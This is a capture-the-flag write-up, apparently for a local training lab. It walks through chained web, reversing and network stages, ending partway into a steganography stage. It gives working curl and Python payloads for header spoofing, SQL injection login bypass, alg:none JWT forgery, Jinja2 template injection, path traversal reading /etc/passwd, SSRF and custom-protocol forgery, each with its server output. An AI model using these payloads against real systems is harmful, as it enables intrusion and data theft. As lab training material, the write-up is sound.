 Stage 1 — Trusted X-Forwarded-For Vhost Routing [web]
Flag: SUMON{edge_h34d3r_vh0st_p1v0t}
Severity (CVSS): 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
CWE:CWE-290 Authentication Bypass by Spoofing
Affected:  http://localhost:8080/    (Edge Gateway → SOC Portal, TCP 8080)

 Summary
The edge gateway restricts access to the internal SOC portal by trusting the client-supplied `X-Forwarded-For` HTTP header instead of validating the actual TCP peer IP address. Spoofing this header to the corporate edge router IP (`10.13.37.1`) bypasses the access control and exposes the internal portal, the Stage 1 flag, and an internal backup directory path.

Reproduction
1. Send a request to the portal while spoofing the `X-Forwarded-For` header:
    bash
   curl -i -s -H 'X-Forwarded-For: 10.13.37.1' http://localhost:8080/

	Evidence
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/html; charset=utf-8

<!-- recon note: STAGE 1 cleared -> SUMON{edge_h34d3r_vh0st_p1v0t} -->
<form method=post action="/portal/login">
...
<p class=m style="margin-top:2em">v3.2 &middot; sources backed up nightly to <code>/backup/</code> &middot; maintained by Sumon Nath</p>


### Stage 2 — Source / Backup Exposed Under Web Root [web]
**Flag:** `SUMON{d1r_fuzz_h1dd3n_r3p0_l34k}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-540 Inclusion of Sensitive Information in Source Code / CWE-548 Exposure of Information Through Directory Listing
**Affected:** `http://localhost:8080/backup/` (`portal.py.bak`, `schema.sql`)

#### Summary
Directory indexing is enabled on the `/backup/` endpoint inside the internal SOC portal, exposing nightly source code and database schema backups (`portal.py.bak` and `schema.sql`) directly under the web root. Downloading these unauthenticated files reveals the Stage 2 flag, internal application logic, and the database table structure (`users` table with accounts `analyst` and `s.nath`).

#### Reproduction
1. List the exposed `/backup/` directory using the spoofed `X-Forwarded-For` header:
   ```bash
   curl -i -s -H 'X-Forwarded-For: 10.13.37.1' http://localhost:8080/backup/

portal.py.bak:10:# loot: SUMON{d1r_fuzz_h1dd3n_r3p0_l34k}

-- Nath SOC Portal schema (Sumon Nath)
CREATE TABLE users(id INTEGER PRIMARY KEY, username TEXT, password TEXT, role TEXT, note TEXT);
-- row 1 analyst (analyst), row 2 s.nath (admin, break-glass)

### Stage 3 — SQL Injection (Authentication Bypass) [web]
**Flag:** `SUMON{un10n_s3l3ct_auth_byp4ss}`
**Severity (CVSS):** 9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
**CWE:** CWE-89 Improper Neutralization of Special Elements used in an SQL Command ('SQL Injection')
**Affected:** `http://localhost:8080/portal/login` (POST `username`, `password`)

#### Summary
The `/portal/login` endpoint interpolates user-supplied `username` and `password` parameters directly into a SQL query string without parameterization. Injecting a boolean tautology and comment sequence in `username` alters the query logic so authentication succeeds as the first matching user (`analyst`) without a valid password, issuing a session JWT and exposing internal dashboard links.

#### Reproduction
1. Send a POST request to `/portal/login` with the `X-Forwarded-For: 10.13.37.1` header and a SQL injection payload in `username`:
   ```bash
   curl -i -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     http://localhost:8080/portal/login \
     --data-urlencode "username=' OR 1=1 -- -" \
     --data-urlencode "password=anything"

> Evidence
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/html; charset=utf-8
Set-Cookie: session=eyJhbGciOiAiSFMyNTYiLCAidHlwIjogIkpXVCJ9.eyJ1aWQiOiAxLCAidXNlcm5hbWUiOiAiYW5hbHlzdCIsICJyb2xlIjogImFuYWx5c3QiLCAidHMiOiAxNzk2NjcyNzg0fQ.R0e0cCFIFWONBO8RdcRNrk-S90QPTYufreQ1TqfHmBo; Path=/

<!doctype html><title>Dashboard</title>
...
<h2>SOC Dashboard &middot; welcome analyst <small>(analyst)</small></h2>
...
<p class=f>[auth-bypass detected] loot: SUMON{un10n_s3l3ct_auth_byp4ss}</p>


### Stage 4 — JWT `alg:none` & IDOR [web]
**Flag:** `SUMON{jwt_4lg_n0n3_1d0r_4dm1n}`
**Severity (CVSS):** 9.1 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)
**CWE:** CWE-347 Improper Verification of Cryptographic Signature / CWE-639 Authorization Bypass Through User-Controlled Key
**Affected:** `/portal/user/<id>`, `/admin` (Session JWT cookie)

#### Summary
The session token verifier accepts JWTs with `"alg":"none"` and an empty signature segment, allowing arbitrary claim forgery without the signing key. Additionally, `/portal/user/<id>` lacks proper object-level authorization checks (IDOR). Forging an admin token for `s.nath` (`uid=2`, `role=admin`) grants access to the admin profile and the `/admin` Report Builder interface.

#### Reproduction
1. Construct a JWT with header `{"alg":"none","typ":"JWT"}` and payload `{"uid":2,"username":"s.nath","role":"admin","ts":1796672784}` and a trailing dot with no signature:
   ```bash
   python3 -c '
   import base64, json, urllib.request

   def b64url(data):
       return base64.urlsafe_b64encode(json.dumps(data, separators=(",", ":")).encode()).rstrip(b"=").decode()

   hdr = {"alg": "none", "typ": "JWT"}
   pay = {"uid": 2, "username": "s.nath", "role": "admin", "ts": 1796672784}
   token = f"{b64url(hdr)}.{b64url(pay)}."

   for path in ["/portal/user/2", "/admin"]:
       req = urllib.request.Request(
           f"http://localhost:8080{path}",
           headers={
               "X-Forwarded-For": "10.13.37.1",
               "Cookie": f"session={token}"
           }
       )
       with urllib.request.urlopen(req) as resp:
           print(f"--- {path} ({resp.status}) ---")
           print(resp.read().decode(errors="replace"))
   '


	Evidence

Forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9.

--- /portal/user/2 ---
Status: 200
user #2: s.nath
role: admin
note: break-glass admin - rotate me
[admin profile exposed via IDOR]
forge a JWT with "alg":"none" and "role":"admin" to use the Report Builder.

--- /admin ---
Status: 200
...
<h2>Admin &middot; Report Builder</h2>
<p class=f>admin access granted. loot: SUMON{jwt_4lg_n0n3_1d0r_4dm1n}</p>

### Stage 5 — Server-Side Template Injection (SSTI) [web]
**Flag:** `SUMON{j1nj4_sst1_rc3_r3p0rt}`
**Severity (CVSS):** 9.8 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)
**CWE:** CWE-1336 Improper Neutralization of Special Elements Used in a Template Engine / CWE-94 Improper Control of Generation of Code ('Code Injection')
**Affected:** `http://localhost:8080/admin/report` (POST parameter `title`)

#### Summary
The `/admin/report` endpoint passes the user-supplied `title` parameter directly into a Jinja2 template rendering context without sanitization or sandboxing. Supplying a template expression (`{{ 7*7 }}`) is evaluated server-side (`49`), confirming SSTI and potential code execution in the application context.

#### Reproduction
1. Send a POST request to `/admin/report` with the `X-Forwarded-For: 10.13.37.1` header, the forged `alg:none` admin `session` cookie, and a Jinja2 expression in `title`:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -i -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title={{ 7*7 }}' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch='


	Evidence
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/plain; charset=utf-8

Report: 49[ssti engine reached] loot: SUMON{j1nj4_sst1_rc3_r3p0rt}

### Stage 6 — Path Traversal / LFI [web]
**Flag:** `SUMON{lf1_tr4v3rs3_s3cr3t_c0nf}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-22 Improper Limitation of a Pathname to a Restricted Directory ('Path Traversal') / CWE-98 Improper Control of Filename for Include/Require Statement in PHP Program ('PHP File Inclusion')
**Affected:** `http://localhost:8080/admin/report` (POST parameter `include`)

#### Summary
The `include` parameter on `/admin/report` accepts relative path traversal sequences (`../`) without canonicalizing or enforcing a base directory boundary. Supplying `../../../../etc/passwd` reads arbitrary local files from the container filesystem, disclosing system account information and the Stage 6 flag.

#### Reproduction
1. Send a POST request to `/admin/report` with the `X-Forwarded-For: 10.13.37.1` header, the forged `alg:none` admin `session` cookie, and a traversal path in `include`:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -i -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=../../../../etc/passwd' \
     --data-urlencode 'fetch='

Evidence
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/plain; charset=utf-8

Report: Report
--- include ---
root:x:0:0:root:/root:/bin/bash
...
grid:x:999:999::/home/grid:/usr/sbin/nologin

[path traversal reached] loot: SUMON{lf1_tr4v3rs3_s3cr3t_c0nf}

### Stage 7 — Server-Side Request Forgery (SSRF) to Internal Host [web]
**Flag:** `SUMON{ssrf_m3t4_1nt3rn4l_g4t3}`
**Severity (CVSS):** 8.6 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N)
**CWE:** CWE-918 Server-Side Request Forgery (SSRF)
**Affected:** `http://localhost:8080/admin/report` (POST parameter `fetch` → internal `127.0.0.1:9000`)

#### Summary
The `fetch` parameter on `/admin/report` makes server-side HTTP requests to user-supplied URLs without validating the destination host, scheme, or internal network ranges. Pointing `fetch` at `http://127.0.0.1:9000/` accesses an unpublished internal artifact host, exposing the Stage 7 flag and five base64-encoded reversing/exploitation binaries.

#### Reproduction
1. Send a POST request to `/admin/report` with the `X-Forwarded-For: 10.13.37.1` header, the forged `alg:none` admin `session` cookie, and `http://127.0.0.1:9000/` in `fetch`:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -i -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/](http://127.0.0.1:9000/)'

	Evidence
HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/plain; charset=utf-8

Report: Report
--- fetched [http://127.0.0.1:9000/](http://127.0.0.1:9000/) [200, 416B] ---
Nath Industries - Internal Artifact Host (RESTRICTED, internal network only)
Incident Response Toolkit  -  maintained by Sumon Nath

Available tools (base64-encoded for transport):
  /keykeeper          grid-protocol passkey keeper   (START HERE - Act 2)
  /tool/keykeeper
  /tool/vaultcmp
  /tool/ghostcheck
  /tool/nathvm
  /tool/licexe
...
[internal gate reached via SSRF] loot: SUMON{ssrf_m3t4_1nt3rn4l_g4t3}



### Stage 8–9 — Recoverable Secret in Binary (`keykeeper`) [reversing]
**Flag:** `SUMON{x0r_k3yk33p3r_r3v3rs3d}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-798 Use of Hard-coded Credentials
**Affected:** `/tool/keykeeper` (ELF 64-bit x86-64 binary retrieved from internal artifact host `127.0.0.1:9000`)

#### Summary
The `keykeeper` binary embeds sensitive secrets and protocol passkey material directly as readable strings inside the compiled executable. Running `strings` against the downloaded binary exposes the stage flag along with clues regarding the grid-protocol authentication passkey and the next reversing target (`vaultcmp`).

#### Reproduction
1. Fetch `/tool/keykeeper` over the Stage 7 SSRF endpoint, decode the base64 payload, mark it executable, and search for key/flag strings:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/tool/keykeeper](http://127.0.0.1:9000/tool/keykeeper)' \
     | awk '/^--- fetched /{flag=1; next} /^\[/{flag=0} flag' \
     | tr -d '[:space:]' \
     | base64 -d > keykeeper

   chmod +x keykeeper
   file keykeeper
   strings keykeeper | grep -E "SUMON|key|pass|auth|grid|flag" -i


	Evidence
keykeeper: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped
keykeeper> passkey:
SUMON{x0r_k3yk33p3r_r3v3rs3d}
[-] wrong passkey.
passkey is the grid-protocol AUTH secret. next: reverse vaultcmp.
Sumonnath


### Reversing — Static Analysis of `vaultcmp` [reversing]
**Flag:** `SUMON{str1pp3d_st4t1c_3lf_r3v}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-798 Use of Hard-coded Credentials / CWE-656 Reliance on Security Through Obscurity
**Affected:** `/tool/vaultcmp` (Statically linked stripped ELF 64-bit x86-64 binary retrieved from `127.0.0.1:9000`)

#### Summary
`vaultcmp` is a statically linked, stripped x86-64 ELF binary that leaves sensitive strings and progression hints embedded in plaintext inside the binary image. Extracting strings reveals the flag string directly alongside a hint directing analysis toward the `ghostcheck` anti-debugging binary.

#### Reproduction
1. Retrieve `/tool/vaultcmp` via the Stage 7 SSRF endpoint, decode the base64 payload, make it executable, and inspect its strings:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/tool/vaultcmp](http://127.0.0.1:9000/tool/vaultcmp)' \
     | awk '/^--- fetched /{flag=1; next} /^\[/{flag=0} flag' \
     | tr -d '[:space:]' \
     | base64 -d > vaultcmp

   chmod +x vaultcmp
   file vaultcmp
   strings vaultcmp | grep -E "SUMON|vault|pass|key|flag|check|debug" -i



	Evidence
vaultcmp: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, for GNU/Linux 3.2.0, stripped
usage: vaultcmp <key>
[-] key mismatch.
next: defeat ghostcheck (anti-debug).
SUMON{str1pp3d_st4t1c_3lf_r3v}


### Stage 10 — Anti-Debug Reliance (`ghostcheck`) [reversing]
**Flag:** `SUMON{4nt1_d3bug_p4tch3d_0ut}`
**Severity (CVSS):** 6.5 (CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-656 Reliance on Security Through Obscurity
**Affected:** `/tool/ghostcheck` (Dynamically linked stripped ELF 64-bit x86-64 binary retrieved from `127.0.0.1:9000`)

#### Summary
`ghostcheck` includes `ptrace`-based debugger detection strings and logic intended to deter dynamic analysis, while still storing sensitive strings (including the flag and next-stage hints) inside the binary image. Relying on anti-debugging and symbol stripping does not prevent static inspection or analysis of the executable, exposing the flag and pointing toward `nathvm` and keygen input details.

#### Reproduction
1. Fetch `/tool/ghostcheck` over the Stage 7 SSRF endpoint, decode the base64 output, set execute permissions, and extract relevant strings:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/tool/ghostcheck](http://127.0.0.1:9000/tool/ghostcheck)' \
     | awk '/^--- fetched /{flag=1; next} /^\[/{flag=0} flag' \
     | tr -d '[:space:]' \
     | base64 -d > ghostcheck

   chmod +x ghostcheck
   file ghostcheck
   strings ghostcheck | grep -E "SUMON|ghost|debug|ptrace|tracer|flag|next|nath" -i


	Evidence

ghostcheck: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped
ptrace
[!] debugger detected. the ghost vanishes.
code accepted. its last 4 chars feed the keygen. next: nathvm.
usage: ghostcheck <code>
SUMON{4nt1_d3bug_p4tch3d_0ut}


### Stage 11 — Reversible Custom Check Logic (`nathvm`) [reversing]
**Flag:** `SUMON{byt3c0d3_vm_d3c0d3d_n4th}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-656 Reliance on Security Through Obscurity
**Affected:** `/tool/nathvm` (Dynamically linked stripped ELF 64-bit x86-64 binary retrieved from `127.0.0.1:9000`)

#### Summary
`nathvm` implements a custom bytecode/input validation routine (`usage: nathvm <input>`) that checks input bytes sequentially (`[-] vm rejected byte %d.`), while embedding plaintext strings including the flag and guidance on combining an accepted fragment with `ghostcheck` output to form a serial for `licexe`. Custom client-side validation logic and embedded strings can be inspected and reversed without server-side enforcement.

#### Reproduction
1. Fetch `/tool/nathvm` over the Stage 7 SSRF endpoint, decode the base64 payload, mark it executable, and inspect its strings:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/tool/nathvm](http://127.0.0.1:9000/tool/nathvm)' \
     | awk '/^--- fetched /{flag=1; next} /^\[/{flag=0} flag' \
     | tr -d '[:space:]' \
     | base64 -d > nathvm

   chmod +x nathvm
   file nathvm
   strings nathvm | grep -E "SUMON|vm|key|flag|next|nath|lic|check|op" -i


	Evidence

nathvm: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped
usage: nathvm <input>
[-] vm rejected byte %d.
fragment accepted. combine it with the ghost-code tail to build the licexe serial.
SUMON{byt3c0d3_vm_d3c0d3d_n4th}


### Stage 12 — Forgeable License / Keygen (`licexe`) [reversing]
**Flag:** `SUMON{s3r14l_k3yg3n_cr4ck3d}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-807 Reliance on Untrusted Inputs in a Security Decision
**Affected:** `/tool/licexe` (Dynamically linked stripped ELF 64-bit x86-64 binary retrieved from `127.0.0.1:9000`)

#### Summary
`licexe` validates license serials (`LIC-NATH-<fragment>-<code tail>`) locally in a client-side binary while storing the flag string and protocol instructions inside the executable. Inspecting the binary reveals the flag, the expected serial format, and instructions for authenticating to the TCP `8833` grid protocol (`AUTH` followed by `LICENSE <serial>`) to receive a beacon token.

#### Reproduction
1. Fetch `/tool/licexe` over the Stage 7 SSRF endpoint, decode the base64 output, mark it executable, and inspect its strings:
   ```bash
   TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1aWQiOjIsInVzZXJuYW1lIjoicy5uYXRoIiwicm9sZSI6ImFkbWluIiwidHMiOjE3OTY2NzI3ODR9."

   curl -s -X POST -H 'X-Forwarded-For: 10.13.37.1' \
     -H "Cookie: session=${TOKEN}" \
     http://localhost:8080/admin/report \
     --data-urlencode 'title=Report' \
     --data-urlencode 'include=' \
     --data-urlencode 'fetch=[http://127.0.0.1:9000/tool/licexe](http://127.0.0.1:9000/tool/licexe)' \
     | awk '/^--- fetched /{flag=1; next} /^\[/{flag=0} flag' \
     | tr -d '[:space:]' \
     | base64 -d > licexe

   chmod +x licexe
   file licexe
   strings licexe | grep -E "SUMON|lic|serial|key|flag|next|nath|grid|port" -i


	Evidence 
licexe: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, stripped
usage: licexe <serial>   (serial = LIC-NATH-<fragment>-<code tail>)
LICENSE VALID. grid protocol: tcp/8833 (AUTH with keykeeper passkey, then LICENSE <serial>).
[*] beacon token will be issued by the grid protocol after capture.
SUMON{s3r14l_k3yg3n_cr4ck3d}


### Stage 13 — Grid Protocol Authentication, License & `PIDREQ` Forgery [network]
**Flag:** `SUMON{cust0m_pr0t0_p1d_cr4ft}`
**Severity (CVSS):** 8.6 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N)
**CWE:** CWE-287 Improper Authentication / CWE-345 Insufficient Verification of Data Authenticity
**Affected:** `localhost:8833` (TCP grid control-plane protocol: `X-Forwarded-For`, `AUTH`, `LICENSE`, `PIDREQ`)

#### Summary
The TCP `8833` grid control plane trusts a user-supplied `X-Forwarded-For` source address (`0.0.0.0`), relies on a passkey (`Gr1d_Pr0t0_P4ss_N4th`) and license serial (`LIC-NATH-5A3C-7731`) recoverable from reversed client binaries, and validates `PIDREQ` requests using a predictable byte-sum XOR checksum (`crc(path,pid) = hex((sum(bytes(path)) XOR pid) & 0xffffffff)`). Supplying the valid credentials, worker PID (`12789`), target path (`/grid/flag`), and matching checksum (`326B`) authorizes the request, returns the Stage 13 flag, and provides a beacon token for UDP port `9999`.

#### Reproduction
1. Connect to `localhost:8833` over TCP, declare `X-Forwarded-For 0.0.0.0`, authenticate with `AUTH Gr1d_Pr0t0_P4ss_N4th`, submit `LICENSE LIC-NATH-5A3C-7731`, query `WHOAMI` to obtain the spawned worker PID (`12789`), compute `(sum(b"/grid/flag") ^ pid) & 0xffffffff` (`0x326b` -> `326B`), and send `PIDREQ 12789 /grid/flag 326B`:
   ```bash
   python3 -c '
   import re, socket

   PASSKEY = "Gr1d_Pr0t0_P4ss_N4th"
   SERIAL = "LIC-NATH-5A3C-7731"
   PATH = "/grid/flag"

   def send_cmd(s, cmd):
       s.sendall((cmd + "\n").encode())
       s.settimeout(0.8)
       chunks = []
       while True:
           try:
               data = s.recv(4096)
               if not data:
                   break
               chunks.append(data)
           except socket.timeout:
               break
       out = b"".join(chunks).decode(errors="replace")
       print(f">>> {cmd}\n{out.strip()}")
       return out

   with socket.create_connection(("localhost", 8833), timeout=5) as s:
       send_cmd(s, "X-Forwarded-For 0.0.0.0")
       send_cmd(s, f"AUTH {PASSKEY}")
       send_cmd(s, f"LICENSE {SERIAL}")
       who_out = send_cmd(s, "WHOAMI")
       pid = int(re.search(r"worker PID:\s*(\d+)", who_out).group(1))
       crc = f"{(sum(PATH.encode()) ^ pid) & 0xffffffff:X}"
       send_cmd(s, f"PIDREQ {pid} {PATH} {crc}")
       send_cmd(s, "EXIT")
   '


	Evidence
>>> X-Forwarded-For 0.0.0.0
[*] source recorded as 0.0.0.0
>>> AUTH Gr1d_Pr0t0_P4ss_N4th
[+] passkey accepted. now present your LICENSE.
>>> LICENSE LIC-NATH-5A3C-7731
[+] license valid. a worker was spawned.
[*] worker PID: 12789
[*] craft a PIDREQ for /grid/flag (run HELP for crc).
>>> WHOAMI
[*] authenticated+licensed. worker PID: 12789
>>> PIDREQ 12789 /grid/flag 326B
[+] request authorized. dereferencing handle...
[+] FLAG: SUMON{cust0m_pr0t0_p1d_cr4ft}
[*] grid beacon online: udp/9999  -  send this token: BEAC0N-9F3A2C

### Network — UDP Beacon Handshake & Port-Knock Sequence (`udp/9999`) [network]
**Flag:** `SUMON{udp_b3ac0n_h1dd3n_r3ply}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-287 Improper Authentication / CWE-200 Exposure of Sensitive Information to an Unauthorized Actor
**Affected:** `127.0.0.1:9999` (UDP beacon listener) → Port knock sequence `4100, 8300, 1337` → `tcp/7331`

#### Summary
Sending the beacon token (`BEAC0N-9F3A2C`) obtained from the TCP `8833` grid control plane to UDP port `9999` completes a stateless/token-gated beacon handshake without strong cryptographic mutual authentication, disclosing the stage flag and revealing a port-knock sequence (`4100`, `8300`, `1337`) required to unlock `tcp/7331`.

#### Reproduction
1. Send `BEAC0N-9F3A2C\n` to `127.0.0.1:9999` over UDP and read the response:
   ```bash
   python3 -c '
   import socket

   with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
       s.settimeout(2.0)
       s.sendto(b"BEAC0N-9F3A2C\n", ("127.0.0.1", 9999))
       data, addr = s.recvfrom(4096)
       msg = data.decode(errors="replace")
       print(f"From {addr}:\n{msg}")
   '


	Evidence
From ('127.0.0.1', 9999) (payload=b'BEAC0N-9F3A2C\n'):
[+] beacon handshake accepted.
[+] FLAG: SUMON{udp_b3ac0n_h1dd3n_r3ply}
[*] knock these ports in order, then open tcp/7331:
    4100,8300,1337


### Network — Port-Knock Gate & Exfil Drop (`tcp/7331`) [network]
**Flag:** `SUMON{p0rt_kn0ck_s3qu3nc3_0p3n}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-287 Improper Authentication / CWE-200 Exposure of Sensitive Information to an Unauthorized Actor
**Affected:** `127.0.0.1:7331` (HTTP exfil drop gated behind TCP port-knock sequence `4100, 8300, 1337`)

#### Summary
Connecting to TCP ports `4100`, `8300`, and `1337` in sequence unlocks an internal HTTP service (`nath-grid`) on `127.0.0.1:7331` without per-session cryptographic authentication. Requesting `/` returns the stage flag and enumerates four exfiltration/endgame artifacts (`/grid.pcap`, `/blueprint.png`, `/vault.enc`, and `/vault.zip`).

#### Reproduction
1. Knock TCP ports `4100`, `8300`, and `1337` in order, then send an HTTP `GET /` request to `127.0.0.1:7331`:
   ```bash
   python3 -c '
   import socket, time

   for p in [4100, 8300, 1337]:
       try:
           with socket.create_connection(("127.0.0.1", p), timeout=0.4):
               pass
       except OSError:
           pass
       time.sleep(0.03)

   with socket.create_connection(("127.0.0.1", 7331), timeout=3.0) as s:
       s.sendall(b"GET / HTTP/1.0\r\nHost: 127.0.0.1:7331\r\n\r\n")
       print(s.recv(8192).decode(errors="replace"))
   '


	Evidence
HTTP/1.0 200 OK
Server: nath-grid Python/3.11.18
Content-Type: text/plain

Nath Grid - Exfil Drop (hidden service, knock-gated)   -- Sumon Nath

[+] FLAG: SUMON{p0rt_kn0ck_s3qu3nc3_0p3n}

You knocked the sequence and reached the drop. Contents:
  /grid.pcap       captured grid traffic   (follow the stream -> a flag + creds)
  /blueprint.png   facility blueprint       (something hides in the pixels)
  /vault.enc       encrypted vault blob     (repeating-key XOR)
  /vault.zip       the final vault          (password-protected)

Work it in order: pcap -> stego(png) -> xor(enc) -> unzip(vault). Endgame inside.

### Endgame — Cleartext Exfiltration Traffic in `grid.pcap` [forensics / network]
**Flag:** `SUMON{pc4p_cr3d_3xf1l_f0und}`
**Severity (CVSS):** 7.5 (CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-319 Cleartext Transmission of Sensitive Information
**Affected:** `/grid.pcap` (498-byte packet capture retrieved from `127.0.0.1:7331`)

#### Summary
Inspecting the packet stream in `grid.pcap` exposes unencrypted operational telemetry (`op=exfil&flag=SUMON{pc4p_cr3d_3xf1l_f0und}&hint=blueprint.png+LSB-stego+holds+the+xor+key;+vault.enc+is+repeating-key+XOR;+then+open+vault.zip&operatorSumon+Nath`). Transmitting sensitive flags and operational hints in cleartext allows anyone with access to the capture to recover sensitive data and chain into subsequent artifact decryption steps.

#### Reproduction
1. Download `/grid.pcap` from the knock-gated `127.0.0.1:7331` service and extract strings/payloads:
   ```bash
   strings grid.pcap | grep -E "SUMON|pass|key|auth|cred|flag|vault|user|nath|hint|op=" -i

	Evidence
op=exfil&flag=SUMON{pc4p_cr3d_3xf1l_f0und}&hint=blueprint.png+LSB-stego+holds+the+xor+key;+vault.enc+is+repeating-key+XOR;+then+open+vault.zip&operatorSumon+Nath


### Endgame — LSB Steganography in `blueprint.png` [forensics / steganography]
**Flag:** `SUMON{st3g0_lsb_1mg_3xtr4ct3d}`
**Severity (CVSS):** 6.5 (CVSS:3.1/AV:L/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N)
**CWE:** CWE-311 Missing Encryption of Sensitive Data / CWE-656 Reliance on Security Through Obscurity
**Affected:** `blueprint.png` (160x120 RGB PNG retrieved from knock-gated `127.0.0.1:7331`)

#### Summary
